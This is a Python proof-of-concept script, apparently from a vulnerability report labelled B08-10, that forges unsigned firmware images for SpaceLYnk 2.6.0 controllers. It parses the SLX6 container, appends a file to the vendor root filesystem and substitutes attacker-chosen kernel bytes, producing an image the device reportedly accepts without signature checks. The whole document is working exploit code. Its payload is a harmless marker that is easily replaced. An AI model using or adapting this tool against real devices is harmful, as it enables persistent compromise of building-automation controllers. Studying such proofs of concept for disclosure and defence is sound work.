#!/usr/bin/env python3
"""B08-10 - build an attacker-forged SpaceLYnk firmware image (SLX6 container).

Container layout (from /sbin/fwsplit + /lib/upgrade/common.sh check_image):
    "SLX6" | ASCII decimal kernel-segment length (8 bytes) | kernel segment | gzip(tar rootfs)

No key, password or secret is needed: the kernel segment is copied verbatim, the data
segment only has to be a valid gzip stream. This script keeps the vendor rootfs tar (so the
device stays bootable), adds a marker file and ships an attacker-chosen "kernel" segment.

usage: make_forged_image.py <stock .img> <output .img>
"""
import gzip, hashlib, io, json, sys, tarfile
from pathlib import Path

MARKER_NAME, MARKER = "etc/B08-10_POC_MARKER", (
    "Forged firmware image accepted by SpaceLYnk 2.6.0 - no signature, key or password required (B08-10 PoC)\n")
KERNEL_TEXT = b"ATTACKER-CONTROLLED KERNEL SEGMENT - B08-10 PoC - SLX6 unsigned update\n"


def split(img: bytes):
    if img[:4] != b"SLX6":
        raise SystemExit("not an SLX6 image")
    klen = int(img[4:12])
    return klen, img[12:12 + klen], img[12 + klen:]


def add_member(tar_bytes: bytes, name: str, data: bytes) -> bytes:
    """Append one regular-file member to a tar stream (raw bytes, no header re-encoding)."""
    body = tar_bytes.rstrip(b"\0")
    if len(body) % 512:                      # partial last block: pad it
        body += b"\0" * (512 - len(body) % 512)
    h = bytearray(512)
    def put(off, size, val):
        assert len(val) <= size
        h[off:off + len(val)] = val
    put(0, 100, name.encode())
    put(100, 8, b"0000644\0"); put(108, 8, b"0000000\0"); put(116, 8, b"0000000\0")
    put(124, 12, ("%011o" % len(data)).encode() + b"\0"); put(136, 12, b"00000000000\0")
    h[148:156] = b" " * 8
    h[156] = ord("0"); put(257, 8, b"ustar  \0"); put(265, 32, b"root"); put(297, 32, b"root")
    put(329, 8, b"0000000\0"); put(337, 8, b"0000000\0")
    chk = sum(h)
    h[148:156] = ("%06o\0 " % chk).encode()
    out = body + bytes(h) + data + b"\0" * (-len(data) % 512)
    out += b"\0" * 1024
    out += b"\0" * (-len(out) % 10240)
    return out


def main(stock: Path, out: Path) -> None:
    img = stock.read_bytes()
    klen, stock_kernel, stock_gz = split(img)
    stock_tar = gzip.decompress(stock_gz)
    # 1) attacker rootfs: vendor tar + one marker file, nothing else touched
    forged_tar = add_member(stock_tar, "./" + MARKER_NAME, MARKER.encode())
    with tarfile.open(fileobj=io.BytesIO(forged_tar)) as t:
        names = t.getnames()
        assert "./" + MARKER_NAME in names and t.extractfile("./" + MARKER_NAME).read() == MARKER.encode()
        assert t.extractfile("./sbin/fwsplit").read() == tarfile.open(fileobj=io.BytesIO(stock_tar)).extractfile("./sbin/fwsplit").read()
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb", mtime=0) as g:
        g.write(forged_tar)
    forged_gz = buf.getvalue()
    # 2) attacker "kernel": no format at all, just bytes
    kernel = (KERNEL_TEXT * (klen // len(KERNEL_TEXT) + 1))[:klen]
    forged = b"SLX6" + ("%8d" % len(kernel)).encode() + kernel + forged_gz
    out.write_bytes(forged)
    meta = {
        "stock_image": stock.name, "stock_sha256": hashlib.sha256(img).hexdigest(),
        "stock_kernel_len": klen, "stock_data_gzip_len": len(stock_gz),
        "forged_image": out.name, "forged_sha256": hashlib.sha256(forged).hexdigest(), "forged_len": len(forged),
        "header_ascii": forged[:12].decode(), "forged_kernel_len": len(kernel),
        "forged_kernel_first_bytes": kernel[:32].decode().strip(),
        "forged_kernel_sha256": hashlib.sha256(kernel).hexdigest(), "forged_data_gzip_len": len(forged_gz),
        "forged_data_gzip_sha256": hashlib.sha256(forged_gz).hexdigest(),
        "rootfs_members": len(names), "marker": "/" + MARKER_NAME, "marker_text": MARKER,
    }
    Path(str(out) + ".json").write_text(json.dumps(meta, indent=2) + "\n")
    print(json.dumps(meta, indent=2))


if __name__ == "__main__":
    main(Path(sys.argv[1]), Path(sys.argv[2]))
